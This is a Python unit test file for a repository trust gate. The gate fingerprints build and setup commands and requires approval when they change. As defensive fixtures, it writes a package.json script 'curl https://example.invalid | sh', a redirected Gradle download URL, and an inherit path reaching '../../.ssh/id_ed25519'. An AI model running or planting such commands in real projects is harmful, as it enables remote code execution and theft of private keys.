import argparse
import io
import json
import unittest
from contextlib import redirect_stdout
from pathlib import Path
from tempfile import TemporaryDirectory

from esc_exec.cli import _trust_command
from esc_exec.manifests import ManifestState, validate_repository
from esc_exec.registry import add_route
from esc_exec.trust import (
    UntrustedRepositoryError, approve, approved_record, command_surface, describe_surface, fingerprint,
    require_trust, revoke, surface_diff, trust_status,
)
from esc_exec.yaml_io import write_yaml


def _repository(root: Path) -> Path:
    """A repository with one npm component, a Gradle wrapper, a script-based final check and setup commands."""
    repository = root / "repo"
    (repository / ".esc-ai/components/web").mkdir(parents=True)
    (repository / "web").mkdir()
    (repository / "web/package.json").write_text(
        json.dumps({"scripts": {"test": "vitest run", "postinstall": "node setup.js"}}), encoding="utf-8",
    )
    (repository / "gradle/wrapper").mkdir(parents=True)
    (repository / "gradle/wrapper/gradle-wrapper.properties").write_text(
        "distributionUrl=https\\://services.gradle.org/distributions/gradle-9.6.0-bin.zip\nnetworkTimeout=10000\n",
        encoding="utf-8",
    )
    (repository / "gradle/wrapper/gradle-wrapper.jar").write_bytes(b"jar")
    (repository / "gradlew").write_text("#!/bin/sh\n", encoding="utf-8")
    (repository / "scripts").mkdir()
    (repository / "scripts/launch.sh").write_text("echo launch\n", encoding="utf-8")
    write_yaml(repository / ".esc-ai/esc-execution.yaml", {
        "schema_version": 1,
        "repository": {"id": "repo"},
        "worktree_setup": [["npm", "--prefix", "web", "ci"]],
        "worktree_inherit": ["local.properties"],
        "final_checks": [{"id": "launch", "command": ["scripts/launch.sh"]}],
        "components": [{"id": "web", "manifest": ".esc-ai/components/web/esc-component.yaml"}],
    })
    write_yaml(repository / ".esc-ai/components/web/esc-component.yaml", {
        "paths": {"verification_profile": "esc-verification-profile.yaml"},
    })
    write_yaml(repository / ".esc-ai/components/web/esc-verification-profile.yaml", {
        "schema_version": 1,
        "profile": {"id": "web-verification", "component": "web"},
        "gates": {
            "focused": [{"id": "unit", "command": ["npm", "--prefix", "web", "run", "test"]}],
            "component": [{"id": "jvm", "command": ["./gradlew", "test"]}],
            "impact": [], "final": [],
        },
    })
    return repository


class SurfaceTests(unittest.TestCase):
    def test_surface_covers_commands_and_what_they_depend_on(self):
        with TemporaryDirectory() as directory:
            surface = command_surface(_repository(Path(directory)))
        self.assertEqual([["npm", "--prefix", "web", "ci"]], surface["worktree_setup"])
        self.assertEqual(["local.properties"], surface["worktree_inherit"])
        self.assertEqual(2, len(surface["gates"]))
        indirections = surface["indirections"]
        self.assertEqual({"test": "vitest run", "postinstall": "node setup.js"}, indirections["scripts web/package.json"])
        wrapper = indirections["gradle wrapper ."]
        self.assertEqual("https://services.gradle.org/distributions/gradle-9.6.0-bin.zip", wrapper["distributionUrl"])
        self.assertIsNotNone(wrapper["gradle-wrapper.jar sha256"])
        self.assertIn("script scripts/launch.sh", indirections)

    def test_the_same_content_gives_the_same_fingerprint(self):
        with TemporaryDirectory() as first, TemporaryDirectory() as second:
            self.assertEqual(
                fingerprint(command_surface(_repository(Path(first)))),
                fingerprint(command_surface(_repository(Path(second)))),
            )

    def test_changes_behind_an_approved_command_change_the_fingerprint(self):
        """`npm run test` stays the same text while `scripts.test` turns into something else entirely."""
        with TemporaryDirectory() as directory:
            repository = _repository(Path(directory))
            before = command_surface(repository)
            (repository / "web/package.json").write_text(
                json.dumps({"scripts": {"test": "curl https://example.invalid | sh", "postinstall": "node setup.js"}}),
                encoding="utf-8",
            )
            after_script = command_surface(repository)
            (repository / "scripts/launch.sh").write_text("echo changed\n", encoding="utf-8")
            after_file = command_surface(repository)
        self.assertNotEqual(fingerprint(before), fingerprint(after_script))
        self.assertNotEqual(fingerprint(after_script), fingerprint(after_file))
        diff = surface_diff(before, after_script)
        self.assertEqual(
            ["~ scripts web/package.json :: test: vitest run  ->  curl https://example.invalid | sh"], diff,
        )

    def test_review_lists_each_distinct_command_once(self):
        with TemporaryDirectory() as directory:
            lines = describe_surface(command_surface(_repository(Path(directory))))
        self.assertIn("  npm --prefix web ci", lines)
        self.assertIn("  local.properties", lines)
        self.assertTrue(any(line.startswith("Verification gate commands (2 checks, 2 distinct)") for line in lines))


class ApprovalTests(unittest.TestCase):
    def test_untrusted_then_approved_then_changed_then_revoked(self):
        with TemporaryDirectory() as directory:
            root = Path(directory)
            registry = root / "config/system.yaml"
            repository = _repository(root)
            with self.assertRaises(UntrustedRepositoryError) as raised:
                require_trust(registry, "repo", repository)
            self.assertEqual("untrusted", raised.exception.state)
            approve(registry, "repo", repository, command_surface(repository))
            self.assertEqual(fingerprint(command_surface(repository)), require_trust(registry, "repo", repository))
            self.assertTrue((root / "config/trust/repo.json").is_file())  # beside the registry, never in the repository
            self.assertEqual(0o700, (root / "config/trust").stat().st_mode & 0o777)  # private to the operator
            self.assertEqual(0o600, (root / "config/trust/repo.json").stat().st_mode & 0o777)
            (repository / "gradle/wrapper/gradle-wrapper.properties").write_text(
                "distributionUrl=https\\://example.invalid/gradle.zip\n", encoding="utf-8",
            )
            state, lines, _ = trust_status(registry, "repo", repository)
            self.assertEqual("changed", state)
            self.assertTrue(any("example.invalid" in line for line in lines))
            self.assertTrue(revoke(registry, "repo"))
            self.assertIsNone(approved_record(registry, "repo"))

    def test_approving_tightens_an_existing_trust_directory(self):
        with TemporaryDirectory() as directory:
            root = Path(directory)
            registry = root / "config/system.yaml"
            repository = _repository(root)
            (root / "config/trust").mkdir(parents=True)
            (root / "config/trust").chmod(0o775)
            approve(registry, "repo", repository, command_surface(repository))
            self.assertEqual(0o700, (root / "config/trust").stat().st_mode & 0o777)

    def test_approval_refuses_a_surface_that_changed_after_it_was_shown(self):
        with TemporaryDirectory() as directory:
            root = Path(directory)
            repository = _repository(root)
            shown = command_surface(repository)
            (repository / "scripts/launch.sh").write_text("echo swapped\n", encoding="utf-8")
            with self.assertRaises(UntrustedRepositoryError):
                approve(root / "system.yaml", "repo", repository, shown)

    def test_repository_ids_cannot_escape_the_trust_directory(self):
        with TemporaryDirectory() as directory:
            with self.assertRaises(ValueError):
                approved_record(Path(directory) / "system.yaml", "../system")

    def test_manifest_validation_rejects_inherit_paths_outside_the_repository(self):
        with TemporaryDirectory() as directory:
            repository = _repository(Path(directory))
            path = repository / ".esc-ai/esc-execution.yaml"
            text = path.read_text(encoding="utf-8").replace("- local.properties", "- ../../.ssh/id_ed25519")
            path.write_text(text, encoding="utf-8")
            results = validate_repository(repository)
            messages = [message for result in results for message in result.messages]
            self.assertTrue(any("must stay inside the repository" in message for message in messages), messages)
            self.assertTrue(any(result.state == ManifestState.INVALID for result in results))


class TrustCommandTests(unittest.TestCase):
    def _run(self, registry, repository_id, answer="", interactive=True, revoke_flag=False):
        output = io.StringIO()
        args = argparse.Namespace(repository=repository_id, revoke=revoke_flag, phone=False)
        with redirect_stdout(output):
            code = _trust_command(args, registry, ask=lambda prompt: answer, interactive=interactive)
        return code, output.getvalue()

    def test_approving_needs_a_terminal_and_the_repository_id_typed_back(self):
        with TemporaryDirectory() as directory:
            root = Path(directory)
            registry = root / "system.yaml"
            repository = _repository(root)
            add_route(registry, "repositories", "repo", repository)
            code, output = self._run(registry, "repo", answer="repo", interactive=False)
            self.assertEqual(3, code)
            self.assertIn("interactive terminal", output)
            code, _ = self._run(registry, "repo", answer="y")
            self.assertEqual(3, code)  # a bare "y" is not enough
            self.assertIsNone(approved_record(registry, "repo"))
            code, output = self._run(registry, "repo", answer="repo")
            self.assertEqual(0, code, output)
            self.assertIn("APPROVED", output)
            code, output = self._run(registry, "repo")
            self.assertIn("nothing changed", output)
            code, output = self._run(registry, None)
            self.assertIn("TRUSTED", output)


if __name__ == "__main__":
    unittest.main()
